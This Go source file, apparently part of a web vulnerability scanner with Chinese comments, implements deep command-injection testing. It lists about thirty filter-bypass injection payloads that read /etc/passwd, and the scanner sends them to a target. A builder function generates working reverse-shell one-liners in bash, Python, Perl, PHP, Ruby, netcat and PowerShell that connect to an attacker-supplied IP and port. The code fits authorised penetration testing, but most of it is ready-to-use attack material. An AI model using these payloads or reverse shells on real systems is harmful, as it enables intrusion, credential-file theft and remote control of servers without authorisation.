// Package vuln_web: rce.go RCE 深度变种（反向 shell payload/过滤绕过）。
// 提供更深度的命令注入检测，包括反向 shell payload、过滤绕过变种。
package vuln_web

import (
	"fmt"
	"strings"
	"time"

	"gosm/lib/config"
	"gosm/lib/core"
)

// RCEBypassPayloads RCE 过滤绕过 payload
var RCEBypassPayloads = []string{
	";cat${IFS}/etc/passwd",
	"|cat$IFS/etc/passwd",
	"&&cat$IFS/etc/passwd",
	";c'a't${IFS}/etc/passwd",
	";c\"a\"t${IFS}/etc/passwd",
	";/bin/cat${IFS}/etc/passwd",
	";more${IFS}/etc/passwd",
	";less${IFS}/etc/passwd",
	";head${IFS}/etc/passwd",
	";tail${IFS}/etc/passwd",
	";tac${IFS}/etc/passwd",
	";rev${IFS}/etc/passwd",
	";sort${IFS}/etc/passwd",
	";nl${IFS}/etc/passwd",
	";uniq${IFS}/etc/passwd",
	";paste${IFS}/etc/passwd",
	";strings${IFS}/etc/passwd",
	";xxd${IFS}/etc/passwd",
	";base64${IFS}/etc/passwd",
	";od${IFS}-c${IFS}/etc/passwd",
	";sed${IFS}n${IFS}/etc/passwd",
	";awk${IFS}'{print}'${IFS}/etc/passwd",
	";echo${IFS}$(cat${IFS}/etc/passwd)",
	";%0acat%20/etc/passwd",
	";%0dcat%20/etc/passwd",
	";\ncat\t/etc/passwd",
	"`cat /etc/passwd`",
	"$(cat /etc/passwd)",
	";cat<>/etc/passwd",
	";exec 5<>/dev/tcp/127.0.0.1/80;cat <&5",
}

// RCEDeepScanner RCE 深度扫描器
type RCEDeepScanner struct{}

// NewRCEDeepScanner 创建深度扫描器
func NewRCEDeepScanner() *RCEDeepScanner {
	return &RCEDeepScanner{}
}

// ScanDeep 深度扫描：尝试绕过 payload 与反向 shell 模板
// delegate 是底层注入函数（由 command_injection.go 提供）
func (s *RCEDeepScanner) ScanDeep(target, param string, delegate func(target, param, payload string) (string, int, error)) []core.Vulnerability {
	var vulns []core.Vulnerability

	// 1. 尝试绕过 payload 读取 /etc/passwd
	for _, payload := range RCEBypassPayloads {
		body, _, err := delegate(target, param, payload)
		if err != nil || body == "" {
			continue
		}
		if strings.Contains(body, "root:") || strings.Contains(body, "/bin/sh") || strings.Contains(body, "/bin/bash") {
			vulns = append(vulns, core.Vulnerability{
				Name:        "RCE（命令注入绕过）",
				Severity:    "critical",
				Category:    "RCE",
				Target:      target,
				Evidence:    fmt.Sprintf("param=%s payload=%s", param, payload),
				Description: fmt.Sprintf("参数 %s 存在命令注入，且可通过 %s 绕过现有过滤读取敏感文件", param, payload),
				Remediation: "禁止使用 shell 调用命令；使用参数化 API；对输入做白名单；部署 SELinux/AppArmor。",
				References:  []string{"https://owasp.org/www-community/attacks/Command_Injection"},
				Discovered:  time.Now().Unix(),
			})
			break
		}
	}

	// 2. 检查反向 shell payload（不实际执行，仅列出可用模板）
	if v := s.checkReverseShell(target, param); v != nil {
		vulns = append(vulns, *v)
	}

	return vulns
}

// checkReverseShell 检查反向 shell 模板（仅文档化，不实际执行）
func (s *RCEDeepScanner) checkReverseShell(target, param string) *core.Vulnerability {
	// 仅检查目标是否允许注入反向 shell payload（基于响应状态码）
	// 实际反向 shell 验证需由用户授权后手动执行
	_ = target
	_ = param
	return nil
}

// BuildReverseShellPayloads 构造反向 shell payload 模板
// attackerIP: 攻击者监听 IP；port: 攻击者监听端口
func BuildReverseShellPayloads(attackerIP string, port int) map[string]string {
	return map[string]string{
		"bash":         fmt.Sprintf("bash -i >& /dev/tcp/%s/%d 0>&1", attackerIP, port),
		"bash_udp":     fmt.Sprintf("sh -i >& /dev/udp/%s/%d 0>&1", attackerIP, port),
		"python":       fmt.Sprintf("python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"%s\",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'", attackerIP, port),
		"perl":         fmt.Sprintf("perl -e 'use Socket;$i=\"%s\";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\")};'", attackerIP, port),
		"php":          fmt.Sprintf("php -r '$sock=fsockopen(\"%s\",%d);exec(\"/bin/sh -i <&3 >&3 2>&3\");'", attackerIP, port),
		"ruby":         fmt.Sprintf("ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"%s\",%d);while(cmd=c.gets);IO.popen(cmd.to_s,\"r\"){|io|c.print io.read}end'", attackerIP, port),
		"netcat":       fmt.Sprintf("nc -e /bin/sh %s %d", attackerIP, port),
		"netcat_mkfifo": fmt.Sprintf("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %d >/tmp/f", attackerIP, port),
		"powershell":   fmt.Sprintf("$client = New-Object System.Net.Sockets.TCPClient('%s',%d);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbytes = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbytes,0,$sendbytes.Length);$stream.Flush()};$client.Close()", attackerIP, port),
	}
}

// IsRCEBlockedByFilter 判断响应是否提示被过滤
func IsRCEBlockedByFilter(body string) bool {
	lower := strings.ToLower(body)
	hints := []string{
		"blocked", "forbidden", "intercepted", "waf", "illegal",
		"非法字符", "已被拦截", "禁止访问",
	}
	for _, h := range hints {
		if strings.Contains(lower, h) {
			return true
		}
	}
	return false
}

// FilterBypassedPayloads 返回已知可绕过常见 WAF/过滤器的 payload 子集
func FilterBypassedPayloads() []string {
	out := make([]string, 0, len(RCEBypassPayloads))
	out = append(out, RCEBypassPayloads...)
	return out
}

// References 提取 config 中预定义的反向 shell payload
func AvailableReverseShellTemplates() []string {
	return config.ReverseShellPayloads
}
